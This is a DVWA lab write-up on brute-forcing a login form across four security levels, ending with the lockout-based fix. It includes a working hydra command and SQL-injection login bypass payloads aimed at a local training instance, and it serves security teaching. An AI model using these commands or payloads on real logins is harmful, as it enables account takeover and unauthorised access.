# Brute Force (DVWA Writeup)

| | |
|---|---|
| **Vulnerability** | Brute Force |
| **OWASP** | A07:2021 – Identification and Authentication Failures |
| **Levels** | Low, Medium, High, and the Impossible fix |
| **Tools** | A web browser, `hydra` |
| **You will learn** | How to guess a login when nothing limits the number of tries |

## The idea

DVWA has a login box that checks a username and password against the database. There is nothing to stop you from trying again and again, so a program can try thousands of passwords until one works. That is brute forcing.

Log in as `admin` / `password`, set the level in **DVWA Security**, then open the Brute Force page.

## Low

The Low code just runs your username and password into a query, with no limit on tries:

```php
$query = "SELECT * FROM `users` WHERE user = '$user' AND password = '$pass';";
```

**Brute force it.** The standard tool is `hydra`. Point it at the login form with a wordlist:

```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt 127.0.0.1 -s 42001 \
  http-get-form "/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:incorrect:H=Cookie\: PHPSESSID=YOUR_SESSION; security=low"
```

(Put your own logged-in `PHPSESSID` in the cookie — copy it from your browser.) Because nothing limits the tries, a short script does the same thing in a blink:

```
cracked: admin / password
   time: 0s for 6 tries
```

**Bonus — the login is also SQL-injectable at Low.** The username goes straight into the query, so you can log in with no password at all:

```
username: admin' -- -
password: anything
```

Real result:

```
Welcome to the password protected area admin' -- -
```

The `admin'` closes the string and `-- -` comments out the password check.

## Medium

Medium runs the input through `mysqli_real_escape_string` (so the SQL-injection login no longer works) and adds a `sleep(2)` on every wrong try:

```php
else {
    sleep( 2 );
    $html .= "...incorrect.";
}
```

A two-second delay does **not** stop brute forcing — it only slows it down. The same script still cracks it, just slower:

```
cracked: admin / password
   time: 8s for 6 tries
```

Six tries took 8 seconds instead of 0, because four wrong guesses slept 2 seconds each. Annoying for an attacker, but not a wall.

## High

High adds an anti-CSRF token that changes on every page load, plus a random `sleep(0-3)`:

```php
checkToken( $_REQUEST[ 'user_token' ], $_SESSION[ 'session_token' ], 'index.php' );
...
sleep( rand( 0, 3 ) );
```

Now a plain tool like `hydra` fails, because each request needs the fresh token from the previous page. But that is easy to script: before each guess, load the page, read the token, then send the guess with it. A few lines do it:

```
cracked: admin / password
```

A token that you can read from the page does not stop an attacker who is already loading the page — it only stops the laziest tools.

## The fix — Impossible

```php
$total_failed_login = 3;
$lockout_time       = 15;   // minutes
...
$data = $db->prepare( 'SELECT * FROM users WHERE user = (:user) AND password = (:password) LIMIT 1;' );
```

Two real defences:

1. **Account lockout.** After 3 failed logins the account is locked for 15 minutes. Now trying thousands of passwords is impossible — you get 3 tries, then you wait.
2. **Prepared statements**, so the login can't be SQL-injected either.

Rate limiting and lockout are the real answer to brute force. A delay or a token only slows an attacker; a lockout stops them.

## Common mistakes

- **Forgetting the session cookie.** The Brute Force page is behind the DVWA login, so your request needs a logged-in `PHPSESSID` cookie.
- **Expecting the SQL-injection login at Medium.** The input is escaped there — brute force the password instead.
- **Thinking the Medium delay protects anything.** It doesn't; it only makes the attack slower.

## Practice

At Low, try the injection `' OR '1'='1' LIMIT 1 -- -` in the username. Why does `LIMIT 1` matter here, and what does the code check with `mysqli_num_rows( $result ) == 1`?

---

[All DVWA writeups](../README.md) | [Command Injection →](../command-injection/README.md)
